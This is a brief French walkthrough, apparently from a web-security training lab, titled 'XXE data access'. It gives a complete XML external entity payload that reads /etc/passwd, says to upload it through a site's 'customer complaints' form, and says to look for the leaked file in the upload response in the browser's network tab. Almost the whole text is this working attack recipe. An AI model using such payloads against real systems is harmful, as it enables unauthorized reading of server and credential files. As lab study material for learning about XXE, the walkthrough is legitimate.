XXE data access

1) creer un fichier .xml contenant ceci:
<?xml version="1.0"?>
<!DOCTYPE xxe [
<!ELEMENT xxe ANY >
<!ENTITY xxe SYSTEM "file:///etc/passwd" >
]>
<xxe>&xxe;</xxe>

2)l'uploader dans le site dans l'onglet 'customer complaints'

finalement) dans le web inspector, on peut aller dans Network et on chope la requete file upload et on regarde dans le reponse (la on a un message d'erreur mais c'est ici qu'on aurait le fichier)
